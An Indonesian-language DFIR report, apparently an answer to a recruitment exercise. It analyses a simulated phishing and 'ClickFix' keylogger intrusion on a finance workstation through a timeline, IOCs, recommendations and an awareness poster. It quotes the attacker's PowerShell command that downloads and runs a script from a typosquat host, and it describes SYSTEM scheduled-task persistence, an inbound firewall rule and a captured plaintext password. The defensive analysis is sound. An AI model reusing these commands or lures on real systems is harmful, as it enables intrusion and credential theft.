# Laporan Analisis Forensik SOC / DFIR: Kasus WKS-FIN-042

- **Host:** `WKS-FIN-042` (`192.168.10.57`)
- **User:** `aris.pramudya` (Divisi Finance — PT Samudra Finance)
- **Tanggal Insiden:** 11 Maret 2025 (Zona waktu: WIB / UTC+7)
- **Sumber Briefing:** [BRIEFING.md](Soal%20Seleksi%20Calon%20AM/BRIEFING.md)

---

## Bagian 1: Cara Analisis (Metodologi SOC/DFIR Step-by-Step)

Saat menghadapi banyak file bukti (*artefak*), kunci utamanya adalah **jangan membaca semua log secara acak dari awal**. Analis SOC bekerja menggunakan metode **pivoting** (berangkat dari 1 petunjuk pasti, lalu ditarik mundur ke penyebab awal dan ditarik maju ke dampaknya).

### Langkah 1 — Pahami Konteks & Mulai dari Trigger (*Alert Triage*)
1. Baca [BRIEFING.md](Soal%20Seleksi%20Calon%20AM/BRIEFING.md) untuk mengetahui target investigasi: host **`WKS-FIN-042`**, user **`aris.pramudya`** (Finance), tanggal **11 Maret 2025**.
2. Buka [edr_alerts.csv](Soal%20Seleksi%20Calon%20AM/edr_alerts.csv). Dari 4 baris log EDR, terdapat 1 alert **Medium** pada **`09:23:52`**:
   - Proses: `schtasks.exe`
   - Detail: Pembuatan scheduled task `\Microsoft\Windows\UpdateHelper` dengan *image* tidak bertanda tangan (*unsigned*), status `Reported - no action (kebijakan report-only)`.
   - **Pivot pertama:** Waktu **`~09:23`** dan nama task **`\Microsoft\Windows\UpdateHelper`**.

### Langkah 2 — Cek Persistensi & Bukti Eksekusi (*Autoruns + Prefetch*)
1. Buka [autoruns_export.csv](Soal%20Seleksi%20Calon%20AM/autoruns_export.csv) untuk melihat file apa yang dijalankan oleh task `\Microsoft\Windows\UpdateHelper`.
   - Ditemukan: **`C:\Users\aris.pramudya\AppData\Roaming\svchost.exe`**, berjalan saat startup (`OnStart`) sebagai **`SYSTEM`**, status **`(unsigned) / Not verified`**.
   - **Red Flag Besar (*Masquerading*):** `svchost.exe` asli Windows **hanya** berada di `C:\Windows\System32\svchost.exe` dan bertanda tangan Microsoft. Jika berada di `AppData\Roaming\`, itu adalah indikasi kuat malware yang menyamar.
2. Konfirmasi apakah file tersebut benar-benar pernah dijalankan lewat [prefetch_listing.csv](Soal%20Seleksi%20Calon%20AM/prefetch_listing.csv):
   - Terlihat **2 entri `SVCHOST.EXE`**:
     - Legal: `C:\Windows\System32\svchost.exe` (`run_count`: `170`)
     - Palsu: `C:\Users\aris.pramudya\AppData\Roaming\svchost.exe` (`run_count`: `1`, `last_run`: **`09:22:03`**)
   - Terlihat juga `POWERSHELL.EXE` dijalankan pada **`09:21:39`**.

### Langkah 3 — Tarik Mundur ke Penyebab Awal (*Root Cause / Initial Access*)
Dengan jendela waktu emas (**`09:00 – 09:25`**), korelasikan 5 artefak sekaligus:
1. **Filter log Sysmon** ([WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv)):
   - File ini berisi **414 baris event**, mayoritas *noise* kerja normal (`EXCEL.EXE`, `OUTLOOK.EXE`, `msedge.exe`, `SearchProtocolHost.exe`).
   - Fokuskan filter pada Event ID penting (`4624/4625/4672` Security, `1` Process Create, `3` Network Connect, `11` File Create, `22` DNS Query) dan singkirkan trafik rutin.
   - Pada baris 22–31 (`09:13:05` – `09:23:18`), seluruh rantai serangan terlihat jelas:
     - DNS query ke **`rnicrosoft.com`** (`38.134.189.93`) — huruf **`r` + `n`** menyamar menyerupai huruf **`m`** (*typosquatting/homoglyph* dari `microsoft.com`).
     - Edge membuka tautan phishing & mengunduh `Downloads\DeviceTrust-Setup.exe`.
     - User membuka PowerShell **Run as Administrator** (`IntegrityLevel High, member of Administrators`).
     - PowerShell mengunduh dan mengeksekusi skrip dari `http://rnicrosoft.com/portal/verify-device.ps1` via `Invoke-Expression` (`IEX`).
     - Tercipta `AppData\Roaming\svchost.exe`, dijalankan, dibuatkan `schtasks` sebagai `SYSTEM`, dan ditambahkan rule Windows Firewall inbound TCP port **`6769`** via `netsh.exe`.
2. **Cocokkan dengan [ConsoleHost_history.txt](Soal%20Seleksi%20Calon%20AM/ConsoleHost_history.txt):**
   - Baris 13 membuktikan perintah `powershell -NoProfile -Command "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://rnicrosoft.com/portal/verify-device.ps1')"` dieksekusi dari terminal PowerShell user.
3. **Cocokkan dengan [browser_history.csv](Soal%20Seleksi%20Calon%20AM/browser_history.csv) & [downloads_listing.csv](Soal%20Seleksi%20Calon%20AM/downloads_listing.csv):**
   - Terlihat urutan navigasi user: `claim?ref=HR-2025-03` (`09:13:14`) → `claim/submit` (`09:14:02`) → download `DeviceTrust-Setup.exe` berukuran `1.315 bytes` (`09:15:16`).
4. **Cari sumber tautan phishing di `inbox_export/`:**
   - Bandingkan 4 file `.eml`: [HR_Slip_Gaji_Maret.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/HR_Slip_Gaji_Maret.eml), [HR_Townhall_Kuartal1.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/HR_Townhall_Kuartal1.eml), [IT_Pemeliharaan_Server.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/IT_Pemeliharaan_Server.eml), dan [HR_Benefit_Claim.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/HR_Benefit_Claim.eml).
   - Tiga email pertama sah: `spf=pass`, `dkim=pass`, `dmarc=pass`, pengirim `@samudra.co.id` dari `103.28.14.9`.
   - Hanya [HR_Benefit_Claim.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/HR_Benefit_Claim.eml) yang janggal:
     - Pengirim: `HRD Benefit <benefit@rnicrosoft.com>` dari `mail.rnicrosoft.com` (`38.134.189.93`).
     - Autentikasi email gagal total: `spf=softfail`, `dkim=none`, `dmarc=fail`.
     - Dikirim menggunakan `X-Mailer: PHPMailer 6.8.1`.
     - Memanfaatkan teknik *social engineering* (iming-iming saldo benefit `Rp 2.450.000` dan tenggat waktu mendesak `14 Maret 2025`).

### Langkah 4 — Bedah Paket Jaringan ([traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap))
1. **Perhatikan Timezone (Jebakan Klasik DFIR):**
   - Timestamp di PCAP tersimpan dalam **UTC**, sedangkan semua log Windows & email menggunakan **WIB (UTC+7)**.
   - Pembuktian: Paket #1 DNS query `outlook.office365.com` tercatat `01:57:20 UTC` = **`08:57:20 WIB`**, cocok persis dengan Sysmon baris 5 (`08:57:20.012`). Semua waktu PCAP harus ditambah **+7 jam**.
2. **Inspeksi HTTP Cleartext (Port 80) ke `38.134.189.93`:**
   - Karena situs phishing menggunakan `http://` (bukan HTTPS), seluruh muatannya terbaca terbuka di PCAP:
     - **Paket #56 (`09:14:02 WIB`) — Pencurian Kredensial SSO:** `POST /benefit/claim/submit` berisi plaintext `emp_id=aris.pramudya&password=Samudra#2025&otp=&submit=Login`.
     - **Paket #58 (`09:14:02 WIB`) — Teknik "ClickFix":** Halaman palsu memerintahkan user membuka PowerShell sebagai Administrator dan menempel (*paste*) perintah IEX `verify-device.ps1`.
     - **Paket #68 (`09:15:16 WIB`) — Binary Malware:** Body HTTP `DeviceTrust-Setup.exe` (`1.315 bytes`, header `MZ...PE`) dapat diekstrak (*carving*), dihitung hash **SHA-256** & **MD5**-nya, dan dibaca string di dalamnya: `BUILD 2.14.7` serta **`SyncEndpoint=38.134.189.93:6769`**.
     - **Paket #78 (`09:21:41 WIB`) — Isi Skrip `verify-device.ps1`:** Terlihat 4 baris perintah PowerShell yang menyalin malware ke `AppData\Roaming\svchost.exe`, menjalankannya, memasang scheduled task `SYSTEM`, dan membuka port firewall `6769`.
     - **Paket #86 (`09:22:06 WIB`) — Beacon/Decoy:** `GET /portal/session.php?cn=WKS-FIN-042&v=1` melapor hostname korban ke attacker sambil menampilkan halaman "Terima kasih, Klaim Anda sedang diproses".
3. **Inspeksi Trafik C2 Port `6769` & Decode Base64:**
   - Di PCAP & Sysmon, terlihat IP attacker **`38.134.189.93` melakukan koneksi INBOUND** ke `192.168.10.57:6769` sebanyak **5 sesi** (`09:23:18`, `10:12:03`, `10:58:51`, `14:05:26`, `15:44:09`). Ini dimungkinkan oleh rule firewall inbound yang dibuat skrip PowerShell.
   - Host korban membalas dengan JSON `{"id":"WKS-FIN-042","op":"hello","v":1}` lalu mengirim **10 paket data (`seq` 1–10)** berisi string **Base64**.
   - Setelah di-decode, seluruh isinya membuktikan malware ini adalah **Keylogger + Active Window Logger**.

### Langkah 5 — Pisahkan *True Positive* vs *Noise/Normal* & Cek Risiko Tersembunyi
- **Aktivitas normal (*benign/noise*):**
  - `08:52:03` Event `4625` (Bad password 1x sebelum berhasil login `08:56:12`) → salah ketik biasa, bukan *brute force*.
  - Trafik ke `192.168.10.10` (`fs01.samudra.local`, SMB 445), `192.168.10.20` (`portal.samudra.local`), `52.97.146.162` (`outlook.office365.com`), dan `23.56.214.44` (CDN Microsoft/Akamai untuk Edge/Windows) → aktivitas kerja normal.
- **Temuan kritis tambahan:**
  1. **Risiko BNI Internet Banking:** Pada `14:40:11 – 14:41:02`, user mengakses `https://ibank.bni.co.id/` (`202.6.211.180`) **saat keylogger masih aktif** (terbukti keylogger masih mengirim `seq=10` pada `15:44:09`).
  2. **Privilege Berlebih:** User Finance (`aris.pramudya`) memiliki hak **Local Administrator** (Event `4672` + `IntegrityLevel High, member of Administrators`). Tanpa hak ini, `schtasks /ru SYSTEM` dan `netsh advfirewall` akan gagal.
  3. **Quick Scan EDR (`11:03:19`) "tidak ada temuan":** Binary `svchost.exe` palsu berukuran kecil/custom (`1.315 bytes`, `BUILD 2.14.7`) sehingga lolos deteksi berbasis *signature*, sementara deteksi perilaku pada `schtasks` hanya diset `report-only`.
  4. **Anomali Baris 14–17 [ConsoleHost_history.txt](Soal%20Seleksi%20Calon%20AM/ConsoleHost_history.txt):** Perintah `Get-Service`, `schtasks /query /fo LIST | findstr /i "Update"`, `whoami /priv`, dan `Get-Process | Where-Object {$_.Path -like "$env:APPDATA*"}` adalah perintah **triage/inspeksi** yang tidak tercatat di Sysmon CSV tanggal 11 Maret (s.d. logoff `17:12`). Perintah ini kemungkinan dijalankan tim IT/SOC saat pengambilan bukti atau di sesi pasca-ekspor log, namun tetap perlu dikonfirmasi ke tim IT untuk memastikan bukan *discovery* oleh penyerang.

---

## Bagian 2: Jawaban Lengkap Tugas Briefing

### 1. Rekonstruksi Kronologi Kejadian (11 Maret 2025, WIB / UTC+7)

| Waktu (WIB) | Tahap Serangan (MITRE ATT&CK) | Aktivitas | Artefak Pendukung |
| :--- | :--- | :--- | :--- |
| `08:52:03` | *(Normal)* | User gagal login 1x (*bad password*), lalu berhasil login interaktif `08:56:12` dengan privilege Admin (`SeBackupPrivilege`, `SeRestorePrivilege`). | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L2-L4) |
| `09:00:35 – 09:00:41` | **Initial Access** (Phishing Link — T1566.002) | Email phishing `Klaim Benefit Kesehatan 2025` dari `benefit@rnicrosoft.com` (`38.134.189.93`) masuk ke inbox korban meski `spf=softfail`, `dkim=none`, `dmarc=fail`. | [HR_Benefit_Claim.eml](Soal%20Seleksi%20Calon%20AM/inbox_export/HR_Benefit_Claim.eml) |
| `09:13:05 – 09:13:22` | **Execution** (User Execution — T1204.001) | Korban mengklik tautan `http://rnicrosoft.com/benefit/claim?ref=HR-2025-03` di Microsoft Edge. DNS me-resolve `rnicrosoft.com` → `38.134.189.93`. | [browser_history.csv](Soal%20Seleksi%20Calon%20AM/browser_history.csv#L9), [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L22-L23), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#41–48) |
| `09:14:02` | **Credential Access** (Phishing Portal) | Korban menginput kredensial SSO di halaman palsu. Terkirim via HTTP POST plaintext: **`emp_id=aris.pramudya&password=Samudra#2025&otp=`**. Halaman membalas dengan instruksi *ClickFix* agar membuka PowerShell as Admin & paste perintah IEX. | [browser_history.csv](Soal%20Seleksi%20Calon%20AM/browser_history.csv#L10), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#56–58) |
| `09:15:16` | **Ingress Tool Transfer** (T1105) | Browser mengunduh payload **`DeviceTrust-Setup.exe`** (`1.315 bytes`, PE binary berisi `SyncEndpoint=38.134.189.93:6769`) ke folder `Downloads`. | [downloads_listing.csv](Soal%20Seleksi%20Calon%20AM/downloads_listing.csv#L2), [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L24), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#66–68) |
| `09:21:02 – 09:21:41` | **Execution** (PowerShell IEX — T1059.001) | Korban membuka PowerShell sebagai Administrator (`IntegrityLevel High`), lalu menjalankan `Invoke-Expression (New-Object Net.WebClient).DownloadString('http://rnicrosoft.com/portal/verify-device.ps1')`. | [ConsoleHost_history.txt](Soal%20Seleksi%20Calon%20AM/ConsoleHost_history.txt#L13), [prefetch_listing.csv](Soal%20Seleksi%20Calon%20AM/prefetch_listing.csv#L5), [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L25-L27), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#76–78) |
| `09:21:41 – 09:22:08` | **Defense Evasion, Persistence & PrivEsc** (T1036.005, T1053.005, T1562.004) | Skrip `verify-device.ps1` melakukan 4 aksi:<br>1. Menyalin `DeviceTrust-Setup.exe` → `C:\Users\aris.pramudya\AppData\Roaming\svchost.exe` (`09:21:41`)<br>2. Menjalankan `svchost.exe` palsu (`09:22:03`)<br>3. Membuat scheduled task `\Microsoft\Windows\UpdateHelper` (`/sc onstart /ru SYSTEM`) (`09:22:05`)<br>4. Membuka Windows Firewall inbound TCP port `6769` dengan nama `"DeviceTrust Sync"` (`09:22:08`). | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L27-L30), [autoruns_export.csv](Soal%20Seleksi%20Calon%20AM/autoruns_export.csv#L4), [prefetch_listing.csv](Soal%20Seleksi%20Calon%20AM/prefetch_listing.csv#L7) |
| `09:22:06` | **C2 Check-in / Decoy** | Request `GET /portal/session.php?cn=WKS-FIN-042&v=1` melapor hostname korban ke server attacker dan menampilkan pesan "Klaim Anda sedang diproses". | [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#86–88) |
| `09:23:18 – 09:24:54` | **Collection & Exfiltration** (Keylogging — T1056.001, T1041) | Sesi C2 #1: Attacker (`38.134.189.93`) terhubung inbound ke port `6769`. Malware membalas `hello` lalu mengirim **6 batch keystrokes (`seq` 1–6)** dalam format Base64 (ketikan Outlook, Edge Rekon Finance, dan Excel `finance-rekon.xlsx`). | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L31), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#93–120) |
| `09:23:52` | *(Deteksi EDR)* | EDR memicu alert **Medium** atas scheduled task `\Microsoft\Windows\UpdateHelper`, tetapi **tidak memblokir** (kebijakan *report-only*). | [edr_alerts.csv](Soal%20Seleksi%20Calon%20AM/edr_alerts.csv#L3) |
| `10:12:03` & `10:58:51` | **Exfiltration** | Sesi C2 #2 (`seq=7`) & Sesi C2 #3 (`seq=8`): Attacker kembali menarik log keystroke dari Excel (`finance-rekon.xlsx`) via inbound port `6769`. | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L72), [L114](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L114), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#131–150) |
| `11:03:19` | *(Scan EDR Gagal Deteksi)* | Quick Scan `MsMpEng.exe` selesai dengan hasil "tidak ada temuan" — malware lolos deteksi *signature*. | [edr_alerts.csv](Soal%20Seleksi%20Calon%20AM/edr_alerts.csv#L4) |
| `14:05:26` | **Exfiltration** | Sesi C2 #4 (`seq=9`): Penarikan log keystroke Outlook (`re: rekon maret`). | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L263), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#173–182) |
| `14:40:11 – 14:41:02` | *(Risiko Tinggi)* | Korban membuka **`https://ibank.bni.co.id/`** (BNI Internet Banking) saat keylogger masih berjalan aktif di latar belakang. | [browser_history.csv](Soal%20Seleksi%20Calon%20AM/browser_history.csv#L14), [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L291) |
| `15:44:09` | **Exfiltration** | Sesi C2 #5 (`seq=10`): Penarikan log keystroke Edge (`Rekon Finance`). | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L342), [traffic.pcap](Soal%20Seleksi%20Calon%20AM/traffic.pcap) (#197–206) |
| `17:12:49` | *(Logoff)* | Korban melakukan logoff (`Event 4634`). Persistensi `SYSTEM` tetap tertanam untuk boot berikutnya. | [WKS-FIN-042_20250311_security_sysmon.csv](Soal%20Seleksi%20Calon%20AM/WKS-FIN-042_20250311_security_sysmon.csv#L415) |

#### Hasil Decode 10 Payload Keylogger Base64 (dari `traffic.pcap`)
- `seq=1` (`09:23:30`): `winlog|aris.pramudya|12.0|Inbox - aris.pramudya@samudra.co.id - Outlook|keystrokes=re: rekon maret[enter]`
- `seq=2` (`09:23:44`): `winlog|aris.pramudya|26.0|Rekon Finance - Microsoft Edge|keystrokes=cari selisih[enter]`
- `seq=3` (`09:23:59`): `winlog|aris.pramudya|41.0|Microsoft Excel - finance-rekon.xlsx|keystrokes=B7:=SUM(B3:B6)[enter]`
- `seq=4` (`09:24:16`): `winlog|aris.pramudya|58.0|Microsoft Excel - finance-rekon.xlsx|keystrokes=A3:realisasi[tab]B3:1250000[enter]`
- `seq=5` (`09:24:32`): `winlog|aris.pramudya|74.0|Inbox - aris.pramudya@samudra.co.id - Outlook|keystrokes=re: rekon maret[enter]`
- `seq=6` (`09:24:54`): `winlog|aris.pramudya|96.0|Rekon Finance - Microsoft Edge|keystrokes=cari selisih[enter]`
- `seq=7` (`10:12:03`): `winlog|aris.pramudya|36723.0|Microsoft Excel - finance-rekon.xlsx|keystrokes=B7:=SUM(B3:B6)[enter]`
- `seq=8` (`10:58:51`): `winlog|aris.pramudya|39531.0|Microsoft Excel - finance-rekon.xlsx|keystrokes=A3:realisasi[tab]B3:1250000[enter]`
- `seq=9` (`14:05:26`): `winlog|aris.pramudya|50726.0|Inbox - aris.pramudya@samudra.co.id - Outlook|keystrokes=re: rekon maret[enter]`
- `seq=10` (`15:44:09`): `winlog|aris.pramudya|56649.0|Rekon Finance - Microsoft Edge|keystrokes=cari selisih[enter]`

---

### 2. Daftar Indikator Kompromi (IOC)

| Kategori | Indikator (IOC) | Keterangan |
| :--- | :--- | :--- |
| **IP Address** | `38.134.189.93` | Server phishing, pengirim email palsu (`mail.rnicrosoft.com`), host payload, dan server C2. |
| **Domain** | `rnicrosoft.com`, `mail.rnicrosoft.com` | Domain *typosquatting* (`r`+`n` meniru `m`). |
| **URL** | `http://rnicrosoft.com/benefit/claim?ref=HR-2025-03`<br>`http://rnicrosoft.com/benefit/claim/submit`<br>`http://rnicrosoft.com/portal/DeviceTrust-Setup.exe`<br>`http://rnicrosoft.com/portal/verify-device.ps1`<br>`http://rnicrosoft.com/portal/session.php?cn=WKS-FIN-042&v=1` | Rangkaian URL phishing, *credential harvesting*, *payload dropper*, dan check-in. |
| **Email** | `benefit@rnicrosoft.com`<br>Subject: `Klaim Benefit Kesehatan 2025 - Konfirmasi Diperlukan (Ref HR-2025-03)`<br>Message-ID: `<20250311090041.7f3a@rnicrosoft.com>`<br>Mailer: `PHPMailer 6.8.1` | Email phishing (`spf=softfail`, `dkim=none`, `dmarc=fail`). |
| **Port & Protokol C2** | TCP Port **`6769`** (Inbound ke workstation) | Komunikasi JSON + Base64 (`{"id":...,"op":"hello","v":1}`, `{"seq":...,"data":...}`, `{"ok":true}`). |
| **File & Path** | `C:\Users\aris.pramudya\Downloads\DeviceTrust-Setup.exe`<br>`C:\Users\aris.pramudya\AppData\Roaming\svchost.exe` | Binary keylogger *unsigned* (`1.315 bytes`); menyamar sebagai `svchost.exe`. |
| **File Hash** | **SHA-256:** `7fee9bd9bb1ec0ac3755faa08952fcd8fdce9b1653bbc5509f9de41dae57c254`<br>**MD5:** `2f6b84c15ab9d328b92fa67b09df211a` | Hash binary `DeviceTrust-Setup.exe` / `svchost.exe` palsu (hasil *carving* dari `traffic.pcap` paket #68). |
| **String Binary** | `BUILD 2.14.7`, `SyncEndpoint=38.134.189.93:6769` | Konfigurasi hardcoded di dalam binary. |
| **Persistence** | Scheduled Task: `\Microsoft\Windows\UpdateHelper` | Berjalan `OnStart` dengan hak **`SYSTEM`**. |
| **Firewall Rule** | Rule Name: `"DeviceTrust Sync"` (`dir=in action=allow localport=6769 protocol=TCP`) | Membuka port inbound `6769` khusus untuk `AppData\Roaming\svchost.exe`. |
| **Prefetch** | `SVCHOST.EXE-7C1D08EA.prefetch` | Bukti eksekusi `svchost.exe` palsu di `AppData\Roaming`. |

---

### 3. Verdict (Kesimpulan Investigasi)

**VERDICT: CONFIRMED COMPROMISED (True Positive — Severitas: HIGH / CRITICAL)**

Workstation **`WKS-FIN-042`** terbukti **100% terkompromi** melalui serangan **Phishing + ClickFix Social Engineering + Custom Keylogger/Backdoor**:

1. **Kompromi Akun (YA — Terbukti):**
   - Kredensial SSO perusahaan milik `aris.pramudya` (**`Samudra#2025`**) berhasil dicuri dalam bentuk plaintext dan tanpa proteksi MFA (`otp=` kosong).
   - Akun **BNI Internet Banking** (`ibank.bni.co.id`) yang diakses pukul `14:41` berisiko tinggi ikut terkompromi karena keylogger masih aktif sepanjang sore hari.
2. **Kompromi Data / Eksfiltrasi (YA — Terbukti):**
   - Malware `svchost.exe` palsu aktif merekam ketikan & judul jendela (*keylogging*) dan telah mengekstrak minimal **10 batch data** dari Outlook, portal Rekon Finance, dan file Excel `finance-rekon.xlsx` ke server C2 `38.134.189.93`.
3. **Persistensi & Eskalasi Hak Akses (YA — Terbukti):**
   - Penyerang telah memiliki **persistensi level `SYSTEM`** melalui Scheduled Task `\Microsoft\Windows\UpdateHelper` serta **lubang firewall permanen** (`DeviceTrust Sync` port TCP `6769` inbound).
   - Hal ini berhasil karena user Finance memiliki hak **Local Administrator** di workstation-nya.
4. **Lateral Movement (Belum Terbukti di Host Ini, Risiko Tinggi):**
   - Di `WKS-FIN-042`, koneksi ke File Server `FS01` (`192.168.10.10:445`) masih berasal dari `EXCEL.EXE` dan `net use Z:` yang wajar. Namun karena penyerang memegang password SSO aktif milik `aris.pramudya`, mereka berpotensi mengakses **Office 365, VPN, portal internal, atau FS01** dari luar.

---

### 4. Rekomendasi Tindakan Selanjutnya

#### A. Segera / Containment (0–1 Jam)
1. **Isolasi jaringan `WKS-FIN-042`** (`192.168.10.57`) dari LAN/internet via EDR atau cabut kabel jaringan (jangan langsung dimatikan paksa jika perlu mengambil *memory dump* forensik).
2. **Reset password & cabut semua sesi aktif** akun `aris.pramudya` di Active Directory, SSO, dan Microsoft 365 (*Revoke Refresh Tokens*).
3. **Blokir IOC di perimeter:** IP `38.134.189.93`, domain `rnicrosoft.com`, serta lalu lintas TCP port `6769` di Firewall, Proxy, dan DNS.
4. **Amankan akses perbankan:** Instruksikan `aris.pramudya` segera mengganti password/PIN/token **BNI Internet Banking** dari perangkat bersih dan memeriksa mutasi rekening terkait.

#### B. Investigasi Lanjutan / Threat Hunting (1–24 Jam)
1. **Audit log login eksternal/internal:** Periksa log Sign-in Office 365, VPN, Domain Controller, dan File Server `FS01` sejak `11 Maret 2025 09:14 WIB` untuk memastikan kredensial `aris.pramudya` belum dipakai dari IP asing.
2. **Email Sweep:** Cari di Mail Gateway (`mx.samudra.co.id`) seluruh penerima email dari `rnicrosoft.com` / IP `38.134.189.93`, lakukan *purge* dari seluruh inbox, dan periksa apakah ada karyawan lain yang mengklik tautan tersebut.
3. **Endpoint Hunting:** Scan seluruh workstation untuk mencari hash `7fee9bd9bb1ec0ac3755faa08952fcd8fdce9b1653bbc5509f9de41dae57c254`, task `\Microsoft\Windows\UpdateHelper`, firewall rule `"DeviceTrust Sync"`, atau file `svchost.exe` di luar `System32`.
4. **Klarifikasi `ConsoleHost_history.txt` baris 14–17:** Konfirmasi apakah perintah triage (`schtasks /query`, `Get-Process` di `APPDATA`, dll.) benar dijalankan oleh tim IT/SOC saat pengambilan bukti.

#### C. Eradication & Recovery
1. Setelah bukti forensik diamankan, **lakukan re-image (install ulang bersih) OS** pada `WKS-FIN-042` karena kompromi sudah mencapai level `SYSTEM`.

#### D. Hardening Jangka Panjang (Preventive)
1. **Terapkan Principle of Least Privilege:** Cabut hak **Local Administrator** dari akun karyawan non-IT (termasuk Finance).
2. **Aktifkan EDR ke Mode Prevent/Block** (bukan `report-only`) dan tambahkan rule perilaku untuk PowerShell `IEX` / `DownloadString`, `svchost.exe` di luar `System32`, dan `netsh advfirewall`.
3. **Perketat Email Security:** Karantina/tolak email dengan `dmarc=fail` + `spf=softfail` di mail gateway dan pasang banner `[EXTERNAL]` untuk email eksternal.
4. **Wajibkan MFA (Multi-Factor Authentication)** pada SSO perusahaan, Office 365, dan VPN.
5. **Batasi Eksekusi PowerShell:** Terapkan *Constrained Language Mode* / AppLocker / WDAC bagi user standar serta aktifkan PowerShell Script Block Logging (Event ID 4104).

---

### 5. Konsep Poster Security Awareness (Karyawan Non-IT & IT)

> ### 🛡️ WASPADA JEBAKAN "KLIK & PASTE"!
> **Satu Perintah Palsu Bisa Membuka Pintu Perusahaan ke Peretas**
> *Program Security Awareness — PT Samudra Finance*
>
> #### 👀 3 Tanda Bahaya yang Wajib Dikenali (Untuk SEMUA Karyawan)
> 1. **Cek Alamat Pengirim & Link dengan Teliti!**
>    - Waspadai domain "kembar palsu" (*typosquatting*): **`rnicrosoft.com`** (`r` + `n`) BUKAN **`microsoft.com`** (`m`).
>    - Portal resmi HRD/Finance selalu menggunakan domain internal perusahaan (`*.samudra.co.id` / `*.samudra.local`) dan **HTTPS** (ikon gembok), bukan HTTP biasa.
> 2. **Jangan Terpancing Rasa Panik atau Iming-Iming Uang!**
>    - *"Saldo benefit Rp 2,45 juta segera hangus!"* adalah taktik penipuan agar korban bertindak terburu-buru.
>    - Selalu verifikasi info benefit/klaim langsung ke tim HRD atau buka portal resmi melalui *bookmark*.
> 3. **DILARANG Copy-Paste Perintah ke PowerShell / CMD!**
>    - **ATURAN EMAS:** Tidak ada proses resmi HRD, Bank, atau Verifikasi Perangkat yang meminta karyawan membuka **PowerShell / Run as Administrator** lalu menempel (*paste*) kode dari website.
>
> #### ⚙️ Checklist Khusus Tim IT & Admin
> - **Least Privilege:** Jangan berikan hak *Local Administrator* pada akun kerja harian karyawan.
> - **Mail Gateway & MFA:** Tolak/karantina email `DMARC=fail` dan wajibkan **MFA** di semua akses SSO.
> - **EDR Active Protection:** Pastikan EDR berada pada mode **Block/Prevent**, bukan *Report-Only*.
> - **Monitor Anomali:** Waspadai `svchost.exe` di luar `System32`, pembuatan `schtasks` oleh user, dan pembukaan port firewall via `netsh`.
>
> #### 🚨 Merasa Terlanjur Klik atau Memasukkan Password?
> **JANGAN PANIK & JANGAN DIAMKAN!**
> 1. **Putuskan koneksi internet/Wi-Fi** komputer segera.
> 2. **Jangan matikan paksa PC** (agar tim SOC dapat melakukan penyelidikan).
> 3. **Segera lapor ke SOC / IT Security:** `soc@samudra.co.id` | Ext. `1337`.
